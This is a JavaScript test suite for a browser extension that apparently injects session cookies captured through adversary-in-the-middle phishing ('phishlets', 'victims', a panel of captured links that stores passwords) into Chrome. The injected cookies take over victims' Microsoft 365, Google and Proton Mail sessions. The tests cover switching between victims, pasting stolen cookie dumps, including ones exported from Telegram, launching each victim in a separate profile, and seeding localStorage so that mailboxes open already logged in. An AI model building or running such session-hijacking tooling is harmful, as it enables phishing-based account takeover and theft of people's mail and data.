'use strict';
/* Offline test for the extension's background worker.
   Chrome APIs are mocked so the cookie writing, isolated-store handling and
   victim-switching logic can be asserted without loading the extension.

   Run: node extension/test.js                                                        */

const fs = require('fs');
const path = require('path');

let pass = 0, fail = 0;
function ok(name, cond, extra) {
  if (cond) { pass++; console.log('  ok   ' + name); }
  else { fail++; console.log('  FAIL ' + name + (extra ? '  -> ' + extra : '')); }
}
function eq(name, got, want) { ok(name, JSON.stringify(got) === JSON.stringify(want), 'got ' + JSON.stringify(got) + ' want ' + JSON.stringify(want)); }

function mockChrome() {
  const stores = { '0': [], '1': [] };
  const storage = {};
  const listeners = {};
  const windows = [];
  const tabs = [];
  let winSeq = 100, tabSeq = 200;

  function strip(d) { return String(d || '').replace(/^\./, ''); }
  function matches(c, f) {
    if (f.storeId && c.storeId !== f.storeId) return false;
    if (f.domain) { const d = strip(c.domain); const q = strip(f.domain); if (d !== q && !d.endsWith('.' + q)) return false; }
    if (f.url) { const host = strip(c.domain); const p = f.url.replace(/^https?:\/\//, '').split('/')[0]; if (host !== p) return false; }
    if (f.name && c.name !== f.name) return false;
    return true;
  }
  const ch = {
    storage: {
      local: {
        get(k, cb) {
          let out;
          if (k == null) out = Object.assign({}, storage);
          else {
            const keys = typeof k === 'string' ? [k] : (Array.isArray(k) ? k : Object.keys(k));
            out = {};
            keys.forEach((x) => { if (storage[x] !== undefined) out[x] = storage[x]; });
          }
          return cb ? cb(out) : Promise.resolve(out);
        },
        set(o, cb) { Object.assign(storage, o); return cb ? cb() : Promise.resolve(); },
        remove(k, cb) { (Array.isArray(k) ? k : [k]).forEach((x) => delete storage[x]); return cb ? cb() : Promise.resolve(); },
      },
      onChanged: { addListener(fn) { listeners.storage = fn; } },
    },
    runtime: {
      onMessage: { addListener(fn) { listeners.msg = fn; } },
      getURL: (p) => 'chrome-extension://test/' + p,
      openOptionsPage() {},
      lastError: null,
      sendNativeMessage(name, msg, cb) {
        const h = ch.__native;
        if (!h) {
          ch.runtime.lastError = { message: 'Specified native messaging host not found.' };
          cb(undefined);
          ch.runtime.lastError = null;
          return;
        }
        Promise.resolve(h(msg)).then((r) => { ch.runtime.lastError = null; cb(r); });
      },
    },
    action: { setBadgeText() {}, setBadgeBackgroundColor() {} },
    cookies: {
      getAll(f, cb) {
        f = f || {};
        const out = [];
        Object.keys(stores).forEach((sid) => stores[sid].filter((c) => matches(c, f)).forEach((c) => out.push(Object.assign({}, c))));
        if (cb) return cb(out);
        return out;
      },
      set(d, cb) {
        const sid = d.storeId || '0';
        if (!stores[sid]) stores[sid] = [];
        const host = d.domain ? d.domain : d.url.replace(/^https?:\/\//, '').split('/')[0];
        const c = { name: d.name, value: d.value, domain: host, path: d.path, secure: d.secure, httpOnly: d.httpOnly, sameSite: d.sameSite, storeId: sid };
        const i = stores[sid].findIndex((x) => x.name === c.name && strip(x.domain) === strip(c.domain) && x.path === c.path);
        if (i >= 0) stores[sid][i] = c; else stores[sid].push(c);
        if (cb) return cb(c);
        return c;
      },
      remove(d, cb) {
        const sid = d.storeId || '0';
        const host = d.url.replace(/^https?:\/\//, '').split('/')[0];
        const before = (stores[sid] || []).length;
        stores[sid] = (stores[sid] || []).filter((c) => !(c.name === d.name && strip(c.domain) === strip(host)));
        const removed = before !== stores[sid].length;
        if (cb) return cb(removed);
        return removed;
      },
    },
    windows: {
      create(o, cb) { const w = { id: ++winSeq, incognito: !!o.incognito }; windows.push(w); return cb ? cb(w) : w; },
      get(id, cb) { const w = windows.find((x) => x.id === id); if (cb) return cb(w); if (!w) throw new Error('no window'); return w; },
      getAll(_o, cb) { return cb ? cb(windows.slice()) : windows.slice(); },
      update(_id, _o, cb) { if (cb) cb(); },
      remove(id, cb) { const i = windows.findIndex((x) => x.id === id); if (i >= 0) windows.splice(i, 1); if (cb) cb(); },
      onRemoved: { addListener(fn) { listeners.winRemoved = fn; } },
    },
    tabs: {
      query(f, cb) { const r = tabs.filter((t) => t.windowId === f.windowId); return cb ? cb(r) : r; },
      create(o, cb) { const t = { id: ++tabSeq, windowId: o.windowId, url: o.url, pinned: !!o.pinned }; tabs.push(t); return cb ? cb(t) : t; },
      update(id, o, cb) { const t = tabs.find((x) => x.id === id); if (t) Object.assign(t, o); if (cb) cb(t); },
      group(_o, cb) { if (cb) cb(1); },
    },
    tabGroups: { update(_id, _o, cb) { if (cb) cb(); } },
    __stores: stores, __storage: storage, __listeners: listeners, __windows: windows, __tabs: tabs,
  };
  return ch;
}

function load(ch, fetchImpl) {
  const src = fs.readFileSync(path.join(__dirname, 'background.js'), 'utf8');
  const factory = new Function('chrome', 'console', 'setTimeout', 'btoa', 'fetch', 'clearTimeout', src +
    '\n;return { onMessage, takeover, clearDomains, isolatedStoreId, liveWindow, getSettings, fetchSession, fetchLink, cookieDetails, parseCookies, takeFromText, storageSeedOf };');
  return factory(ch, { log() {} }, setTimeout, (s) => Buffer.from(s).toString('base64'),
    fetchImpl || (async () => { throw new Error('no fetch'); }), clearTimeout);
}

function cookie(name, domain, value, extra) {
  return Object.assign({ name, value, domain, path: '/', secure: true, httpOnly: true, sameSite: 'Lax', expirationDate: Math.floor(Date.now() / 1000) + 86400 }, extra || {});
}
function payload(id, user, cookies) {
  return { session_id: id, phishlet: 'o365', username: user, remote_addr: '1.2.3.4', target_url: 'https://www.x.test/', cookies, count: cookies.length };
}

(async function main() {
  console.log('\nbackground worker');
  let ch = mockChrome();
  let bg = load(ch);

  // 1. isolated takeover writes into the incognito store, never the default one
  let r = await bg.takeover(payload(1, 'alice@contoso.com', [cookie('ESTSAUTH', '.contoso.com', 'A'), cookie('OHost', 'x.test', 'h', { sameSite: 'no_restriction', secure: false })]), 'isolated');
  eq('isolated: cookies set', r.success, 2);
  eq('isolated: nothing written to the default profile', ch.__stores['0'].length, 0);
  eq('isolated: both cookies land in the incognito store', ch.__stores['1'].length, 2);
  ok('isolated: reports the private window', r.where === 'private window', r.where);
  ok('isolated: opened a window with the target tab', ch.__tabs.some((t) => t.url === 'https://www.x.test/'));

  // 2. sameSite=none without secure must be upgraded, or Chrome rejects it
  const oh = ch.__stores['1'].find((c) => c.name === 'OHost');
  ok('sameSite=none upgraded to secure', oh && oh.secure === true);

  // 3. switching victims clears the previous victim's cookies on those domains
  r = await bg.takeover(payload(2, 'bob@contoso.com', [cookie('ESTSAUTH', '.contoso.com', 'B')]), 'isolated');
  eq('switch: old cookie replaced', ch.__stores['1'].filter((c) => c.name === 'ESTSAUTH')[0].value, 'B');
  ok('switch: stale cookie from the other domain cleared', !ch.__stores['1'].some((c) => c.name === 'OHost'));
  ok('switch: clearing is reported', r.cleared >= 1, String(r.cleared));

  // 4. the incognito store is reused (one isolated window), not duplicated
  eq('one isolated window only', ch.__windows.length, 1);
  ok('no second window created on re-inject', ch.__windows.length === 1);

  // 5. __Host- cookies must be host-only + path=/ + secure
  const details = bg.cookieDetails({ name: '__Host-A', value: 'v', domain: 'x.test', path: '/', secure: true, sameSite: 'Lax' }, '1');
  ok('__Host- drops the domain attribute', details.domain === undefined);
  ok('__Host- forces secure', details.secure === true);
  eq('__Host- keeps path=/', details.path, '/');

  // 6. here mode writes into the default store and opens a normal tab
  const winBefore = ch.__windows.length;
  r = await bg.takeover(payload(3, 'carol@x.test', [cookie('A', '.x.test', '1')]), 'here');
  eq('here: written to the default profile', ch.__stores['0'].length, 1);
  eq('here: no new window', ch.__windows.length, winBefore);
  ok('here: reports this profile', r.where === 'this profile');

  // 7. recent list is bounded + most recent first, with cookies kept for replay
  const recent = ch.__storage.recent;
  ok('recent list recorded', Array.isArray(recent) && recent.length === 3, String(recent && recent.length));
  eq('recent is newest first', recent[0].id, 3);
  ok('recent keeps cookies for offline replay', (recent[0].cookies || []).length === 1);
  ok('recent bounded to 8', recent.length <= 8);

  // 8. active reflects the isolated victim (not the "here" one)
  ok('active session tracked', ch.__storage.active && ch.__storage.active.id === 2);

  // 9. clearIsolated removes the isolated victim's cookies only
  let cres = await bg.onMessage({ action: 'clearIsolated' });
  ok('clear trimmed the isolated store', ch.__stores['1'].length === 0, String(ch.__stores['1'].length));
  ok('clear left the default profile alone', ch.__stores['0'].length === 1);
  ok('clear reported a count', cres.cleared >= 1);

  // 10. settings round-trip + defaults
  let s = await bg.getSettings();
  eq('default mode is a normal window', s.mode, 'normal');
  await bg.onMessage({ action: 'settings', patch: { autoOpen: true, dashboardUrl: 'https://panel.test' } });
  s = await bg.getSettings();
  ok('settings persist', s.autoOpen === true && s.dashboardUrl === 'https://panel.test');

  // 11. no dashboard url -> injectById reports it instead of throwing
  const byId = await bg.onMessage({ action: 'injectById', id: 99 });
  ok('injectById without creds fails cleanly', byId.error === 'no fetch', String(byId.error));

  // 12. window closed -> isolated state is dropped
  await ch.__listeners.winRemoved(ch.__windows[0].id);
  await new Promise((r) => setTimeout(r, 20));
  ok('closing the window clears the active victim', !ch.__storage.active);
  ok('closing the window forgets the window', ch.__storage.winIds === undefined);

  // 13. unknown action
  const unk = await bg.onMessage({ action: 'nope' });
  ok('unknown action handled', !!unk.error);

  console.log('\nwindow targets');
  ch = mockChrome();
  bg = load(ch);

  // normal target: default jar, a normal (non-incognito) window
  r = await bg.takeover(payload(10, 'dave@x.test', [cookie('N1', '.x.test', 'v')]), 'normal');
  eq('normal: written to the default jar', ch.__stores['0'].length, 1);
  ok('normal: window is not incognito', ch.__windows[ch.__windows.length - 1].incognito === false);
  ok('normal: reported as a normal window', r.where === 'normal window', r.where);

  // incognito and normal are tracked as separate windows
  r = await bg.takeover(payload(11, 'erin@y.test', [cookie('I1', '.y.test', 'v')]), 'incognito');
  eq('two windows tracked', Object.keys(ch.__storage.winIds).length, 2);
  ok('separate jars', ch.__stores['1'].length === 1 && ch.__stores['0'].length === 1);

  // clear only touches the jars we wrote to
  const touched = ch.__storage.touchedStores;
  ok('touched stores recorded', touched && touched.incognito && touched.default, JSON.stringify(touched));
  ok('active carries a name', !!ch.__storage.active.name);
  await bg.onMessage({ action: 'rename', name: 'alice - tenant A' });
  eq('rename applied', ch.__storage.active.name, 'alice - tenant A');
  await bg.onMessage({ action: 'clearIsolated' });
  eq('clear emptied the incognito jar', ch.__stores['1'].length, 0);
  eq('clear emptied the normal jar too', ch.__stores['0'].length, 0);
  ok('clear dropped the live pointer', !ch.__storage.active);

  console.log('\nname prefix');
  ch = mockChrome();
  bg = load(ch);
  await bg.onMessage({ action: 'settings', patch: { namePrefix: 'camp-' } });
  await bg.takeover(payload(12, 'frank@x.test', [cookie('F', '.x.test', 'v')]), 'normal');
  eq('prefix applied to the window name', ch.__storage.active.name, 'camp-frank@x.test');
  await bg.takeover(payload(13, 'gina@x.test', [cookie('G', '.x.test', 'v')]), 'normal', { name: 'explicit' });
  eq('explicit name wins', ch.__storage.active.name, 'explicit');
  await bg.onMessage({ action: 'settings', patch: { namePrefix: 'camp' } });
  await bg.takeover(payload(14, 'h@x.test', [cookie('H', '.x.test', 'v')]), 'normal');
  eq('prefix without a separator gets a space', ch.__storage.active.name, 'camp h@x.test');

  console.log('\ncookie paste-in parser');
  ch = mockChrome();
  bg = load(ch);

  let p = bg.parseCookies('[{"name":"A","value":"1","domain":".contoso.com"},{"name":"B","value":"2"}]', 'https://login.microsoftonline.com/');
  eq('json array parsed', p.cookies.length, 2);
  eq('json: only the entry with a domain kept? no - host fallback used', p.cookies[1].domain, 'login.microsoftonline.com');
  ok('json format labelled', p.format === 'json');

  p = bg.parseCookies('{"cookies":[{"name":"ESTSAUTH","value":"xyz","domain":".contoso.com","sameSite":"no_restriction","secure":true,"expirationDate":1999999999}]}', 'https://x.test/');
  eq('our export shape parsed', p.cookies.length, 1);
  eq('sameSite preserved', p.cookies[0].sameSite, 'no_restriction');
  eq('expiry preserved', p.cookies[0].expirationDate, 1999999999);

  p = bg.parseCookies('{"a":"1","b":"2"}', 'https://x.test/');
  eq('name/value map parsed', p.cookies.length, 2);
  eq('map cookies hang off the target host', p.cookies[0].domain, 'x.test');

  p = bg.parseCookies('Cookie: foo=bar; baz=qux', 'https://x.test/');
  eq('Cookie: header parsed', p.cookies.length, 2);
  eq('header values split right', p.cookies[1].name, 'baz');
  eq('header value kept', p.cookies[1].value, 'qux');

  p = bg.parseCookies('a=1;b=2;\nc=3', 'https://x.test/');
  eq('document.cookie style parsed', p.cookies.length, 3);

  p = bg.parseCookies('a=1; b=2', '');
  ok('plain text without a target errors', !!p.error, JSON.stringify(p.error));

  p = bg.parseCookies('{not json', 'https://x.test/');
  ok('invalid json errors', /invalid JSON/.test(p.error), p.error);

  p = bg.parseCookies('', 'https://x.test/');
  ok('empty errors', !!p.error);

  p = bg.parseCookies('[{"value":"nodomain"}]', 'https://x.test/');
  ok('nameless entries dropped', p.error !== '' || p.cookies.length === 0, JSON.stringify(p));

  console.log('\npaste-in takeover end to end');
  ch = mockChrome();
  bg = load(ch);
  const pr = await bg.onMessage({
    action: 'paste', mode: 'incognito',
    targetUrl: 'https://login.microsoftonline.com/',
    name: 'pasted victim',
    text: '[{"name":"ESTSAUTH","value":"tok","domain":".contoso.com","httpOnly":true,"secure":true},{"name":"__Host-ID","value":"h","domain":"login.microsoftonline.com","path":"/","secure":true}]',
  });
  eq('paste reported a parse count', pr.parsed, 2);
  eq('paste wrote both cookies', pr.success, 2);
  ok('paste went to the incognito jar', ch.__stores['1'].length === 2 && ch.__stores['0'].length === 0);
  ok('paste opened the target', ch.__tabs.some((t) => t.url === 'https://login.microsoftonline.com/'));
  eq('paste used the given name', ch.__storage.active.name, 'pasted victim');
  ok('paste is marked in recent', (ch.__storage.recent || [])[0].id.indexOf('paste-') === 0);

  console.log('\ntelegram export without a target url');
  ch = mockChrome();
  bg = load(ch);
  const tg = JSON.stringify([
    { name: '__Secure-1PSID', value: 'g.a000', domain: 'google.com', hostOnly: false, path: '/', secure: true, httpOnly: true, sameSite: 'Lax' },
    { name: '__Host-GAPS', value: '1:abc', domain: 'accounts.google.com', hostOnly: true, path: '/', secure: true, httpOnly: true, sameSite: 'Lax' },
    { name: 'OTZ', value: '8899', domain: 'accounts.google.com', hostOnly: true, path: '/', secure: false, httpOnly: false, sameSite: 'Lax' },
  ]);
  const tgres = await bg.onMessage({ action: 'paste', mode: 'incognito', name: 'telegram victim', text: tg });
  eq('telegram export parsed', tgres.parsed, 3);
  eq('target derived from the login domain', tgres.target, 'https://accounts.google.com/');
  ok('derived target was opened', ch.__tabs.some((t) => t.url === 'https://accounts.google.com/'));

  const hd = bg.cookieDetails({ name: '__Host-GAPS', value: '1:abc', domain: 'accounts.google.com', path: '/', secure: true });
  ok('__Host- cookie omits the domain (host-only)', !hd.domain, JSON.stringify(hd));
  ok('__Host- cookie forced secure', hd.secure === true);

  const nd = bg.cookieDetails({ name: 'SID', value: 'x', domain: 'google.com', path: '/', secure: true });
  ok('ordinary cookie keeps its domain', nd.domain === 'google.com');

  const sug = bg.onMessage({ action: 'parse', text: '[{"name":"SID","value":"1","domain":"mail.example.test"},{"name":"X","value":"2","domain":"accounts.example.test"}]' });
  eq('parse offers a login host as the target', (await sug).suggest, 'https://accounts.example.test/');

  const bad = await bg.onMessage({ action: 'paste', text: 'a=1', targetUrl: 'nope' });
  ok('paste rejects a bad target url', /target URL/.test(bad.error), bad.error);

  const dry = await bg.onMessage({ action: 'parse', text: 'a=1; b=2', targetUrl: 'https://x.test/' });
  eq('parse action previews the count', dry.count, 2);

  console.log('\nsettings migration');
  let mc = mockChrome();
  mc.__storage.settings = { mode: 'isolated' };           // the old v2.0 default
  eq('legacy "isolated" migrates to a normal window', (await load(mc).getSettings()).mode, 'normal');
  mc = mockChrome();
  mc.__storage.settings = { mode: 'incognito', schema: 2 }; // a deliberate choice
  eq('an explicit incognito choice is kept', (await load(mc).getSettings()).mode, 'incognito');

  console.log('\nprofile mode (native host)');
  ch = mockChrome();
  const launches = [];
  ch.__native = (m) => {
    if (m.action === 'ping') return { ok: true, browser: '/Applications/Brave', family: 'chromium', canProfile: true, extId: 'abc' };
    launches.push(m);
    return { ok: true, profile: '/profiles/' + m.name, pid: 4242 };
  };
  bg = load(ch);
  const prof = await bg.takeover(payload(30, 'zoe@x.test', [cookie('Z', '.x.test', 'v')]), 'profile');
  ok('profile: reported as an own profile', prof.where === 'own profile', prof.where);
  eq('profile: no window created in this browser', ch.__windows.length, 0);
  eq('profile: this profile\'s jars untouched', ch.__stores['0'].length + ch.__stores['1'].length, 0);
  eq('profile: one launch message', launches.length, 1);
  const packed = launches[0] && launches[0].payload;
  ok('profile: session travelled in the launch payload', !!packed);
  const decoded = JSON.parse(Buffer.from(packed.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8'));
  eq('profile: payload carries the target', decoded.u, 'https://www.x.test/');
  eq('profile: payload carries the cookie', decoded.c[0].name, 'Z');
  ok('profile: window is still tracked as active', !!ch.__storage.active);

  // host missing -> degrade to a normal window rather than failing
  ch = mockChrome();
  ch.__native = null;
  bg = load(ch);
  const noHost = await bg.takeover(payload(31, 'yan@x.test', [cookie('Y', '.x.test', 'v')]), 'profile');
  ok('profile without a host degrades', /normal window/.test(noHost.where), noHost.where);
  eq('profile fallback still wrote cookies', ch.__stores['0'].length, 1);

  // host present but the browser cannot force-load an extension (Firefox)
  ch = mockChrome();
  let ffLaunches = 0;
  ch.__native = (m) => {
    if (m.action === 'ping') return { ok: true, browser: '/usr/bin/firefox', family: 'firefox', canProfile: false };
    ffLaunches++;
    return { ok: true, profile: '/p/x', pid: 1 };
  };
  bg = load(ch);
  const ffres = await bg.takeover(payload(32, 'zoe@x.test', [cookie('Z', '.x.test', 'v')]), 'profile');
  ok('firefox profile request falls back to a window', /normal window/.test(ffres.where), ffres.where);
  eq('firefox: no native launch attempted', ffLaunches, 0);
  eq('firefox: cookies written locally', ch.__stores['0'].length, 1);

  console.log('\ntruthful auto-open');
  ch = mockChrome();
  bg = load(ch);
  await bg.onMessage({ action: 'settings', patch: { autoOpen: true, dashboardUrl: 'https://panel.test' } });
  await bg.onMessage({ action: 'sessions', list: [] });   // first push is never "new"
  let r1 = await bg.onMessage({ action: 'sessions', list: [
    { id: 1, has_tokens: true, usable: false },  // email only
    { id: 2, has_tokens: true, usable: true },   // authenticated
  ] });
  eq('only the authenticated session counts as a capture', r1.fresh, 1);
  let r2 = await bg.onMessage({ action: 'sessions', list: [{ id: 3, has_tokens: true, usable: false }] });
  eq('a partial session does not bad-raise', r2.fresh, 0);

  console.log('\nlive links and new controls');
  const protonLink = {
    token: 'fa835b51b4ab4b784902dfb3f1e1e775b40b46157d948d71eab2c8de7fd5deb0',
    username: 'lissapendragon@protonmail.com', provider_label: 'Proton Mail', provider_host: 'account.proton.me',
    password: 'pw', kind: 'dynamic', phishlet: 'dynamic', status: 'verified', campaign: 'universal',
    cookie_count: 17, session_db_id: 1334, session_exists: true, can_transfer: true,
    takeover_url: 'https://go.example/c/universal/portal?sid=abc&takeover=1', updated_at: 1798828184,
  };
  const dashPayload = {
    session_id: 1334, link_token: protonLink.token, link_label: '', phishlet: 'dynamic', kind: 'dynamic',
    username: 'lissapendragon@protonmail.com', password: 'pw',
    target_url: 'https://mail.proton.me/u/1/inbox#category=primary',
    provider_label: 'Proton Mail', provider_host: 'account.proton.me', status: 'verified', count: 2,
    cookies: [cookie('Session-Id', '.proton.me', 's1'), cookie('AUTH-1', 'account.proton.me', 'a1')],
  };
  const fetches = [];
  ch = mockChrome();
  ch.__fetch = async (url, opts) => {
    fetches.push({ url: String(url), opts: opts || {} });
    if (String(url).endsWith('/api/v1/bitm-links')) return { ok: true, status: 200, json: async () => ({ links: [protonLink] }) };
    if (String(url).endsWith('/api/v1/bitm-links/' + protonLink.token + '/cookies')) return { ok: true, status: 200, json: async () => dashPayload };
    if (String(url).endsWith('/api/v1/me')) return { ok: true, status: 200, json: async () => ({ username: 'admin', version: '4.0.0' }) };
    return { ok: false, status: 404, json: async () => ({}) };
  };
  bg = load(ch, ch.__fetch);
  await bg.onMessage({ action: 'settings', patch: { dashboardUrl: 'https://panel.test', user: 'admin', pass: 'pw' } });

  const synced = await bg.onMessage({ action: 'syncDashboard' });
  eq('dashboard sync stores live links', synced.count, 1);
  ok('sync used the bitm-links endpoint', fetches.some((f) => f.url.endsWith('/api/v1/bitm-links')));
  ok('sync sends basic auth when configured', fetches.some((f) => f.opts.headers && /^Basic /.test(f.opts.headers.Authorization || '')));
  const st1 = await bg.onMessage({ action: 'state' });
  eq('state exposes saved live links', st1.links.length, 1);
  eq('live link metadata kept', st1.links[0].provider_label, 'Proton Mail');

  // Live-link transfer fetches cookies from the dashboard and opens the inbox.
  const linkRes = await bg.onMessage({ action: 'injectLink', token: protonLink.token, mode: 'incognito' });
  eq('live link transfer wrote cookies', linkRes.success, 2);
  ok('live link opened the verified inbox URL', ch.__tabs.some((t) => t.url === 'https://mail.proton.me/u/1/inbox#category=primary'));
  ok('live link active carries provider', ch.__storage.active && ch.__storage.active.provider === 'Proton Mail');
  eq('live link active carries link token', ch.__storage.active.linkToken, protonLink.token);
  ok('live link recent item can be replayed', (ch.__storage.recent || [])[0].linkToken === protonLink.token);

  const dtest = await bg.onMessage({ action: 'dashboardTest' });
  ok('dashboard test reports the logged-in user', dtest.ok === true && dtest.user === 'admin');

  // removeRecent / clearRecent / linkRemove controls
  const rem = await bg.onMessage({ action: 'removeRecent', id: ch.__storage.recent[0].id });
  eq('removeRecent drops one entry', rem.removed, 1);
  await bg.onMessage({ action: 'clearRecent' });
  ok('clearRecent empties the list', !ch.__storage.recent);
  const lrem = await bg.onMessage({ action: 'linkRemove', token: protonLink.token });
  eq('linkRemove hides from extension list', lrem.removed, 1);
  ok('linkRemove leaves state empty', !ch.__storage.links);

  console.log('\ntarget URL guard and empty payloads');
  ch = mockChrome();
  bg = load(ch);
  const noCookies = await bg.onMessage({ action: 'inject', payload: { session_id: 5, cookies: [] }, mode: 'normal' });
  ok('empty cookie transfer is rejected clearly', /no cookies/i.test(noCookies.error || ''), noCookies.error);
  const noTarget = await bg.onMessage({ action: 'inject', payload: { session_id: 6, target_url: '', cookies: [cookie('SID', 'accounts.google.com', 'v')] }, mode: 'incognito' });
  eq('missing target falls back to cookie domain', noTarget.success, 1);
  ok('fallback target was opened', ch.__tabs.some((t) => t.url === 'https://accounts.google.com/'));

  console.log('\nprovider storage seed and host-only cookies');
  ch = mockChrome();
  bg = load(ch);
  const seed = bg.storageSeedOf({
    provider_storage: JSON.stringify({
      u: 'https://mail.proton.me/u/1/inbox',
      ls: { 'ps-1': '{"UID":"x"}' }, ss: { 'w-x': '1' },
    }),
  });
  ok('provider storage seed parses origin', !!seed && seed.origin === 'https://mail.proton.me' && seed.host === 'mail.proton.me');
  eq('provider storage seed keeps localStorage', seed && seed.ls['ps-1'], '{"UID":"x"}');
  eq('provider storage seed keeps sessionStorage', seed && seed.ss['w-x'], '1');
  ok('empty/bad storage seed is ignored', bg.storageSeedOf({ provider_storage: '{bad' }) === null && bg.storageSeedOf({}) === null);
  const hostOnly = bg.cookieDetails({ name: 'AUTH-1', value: 'v', domain: 'mail.proton.me', hostOnly: true, path: '/api/', secure: true, httpOnly: true, sameSite: 'Lax' });
  ok('host-only cookie omits the domain attribute', hostOnly.domain === undefined, JSON.stringify(hostOnly));
  eq('host-only cookie URL keeps its path', hostOnly.url, 'https://mail.proton.me/api/');
  const domCookie = bg.cookieDetails({ name: 'Session-Id', value: 'v', domain: '.proton.me', hostOnly: false, path: '/', secure: true, httpOnly: true, sameSite: 'Lax' });
  ok('domain cookie keeps its domain', domCookie.domain === '.proton.me');
  // seed.js is syntactically valid and its document_start script is packaged
  const seedSrc = fs.readFileSync(path.join(__dirname, 'seed.js'), 'utf8');
  ok('seed.js parses and consumes storageSeed', /storageSeed/.test(seedSrc) && (() => { try { new Function(seedSrc); return true; } catch (e) { return false; } })());
  const man = JSON.parse(fs.readFileSync(path.join(__dirname, 'manifest.json'), 'utf8'));
  ok('manifest includes seed.js at document_start', (man.content_scripts || []).some((c) => (c.js || []).indexOf('seed.js') >= 0 && c.run_at === 'document_start'));

  console.log('\n' + pass + ' passed, ' + fail + ' failed');
  process.exit(fail ? 1 : 0);
})().catch((e) => { console.error('harness error:', e); process.exit(1); });
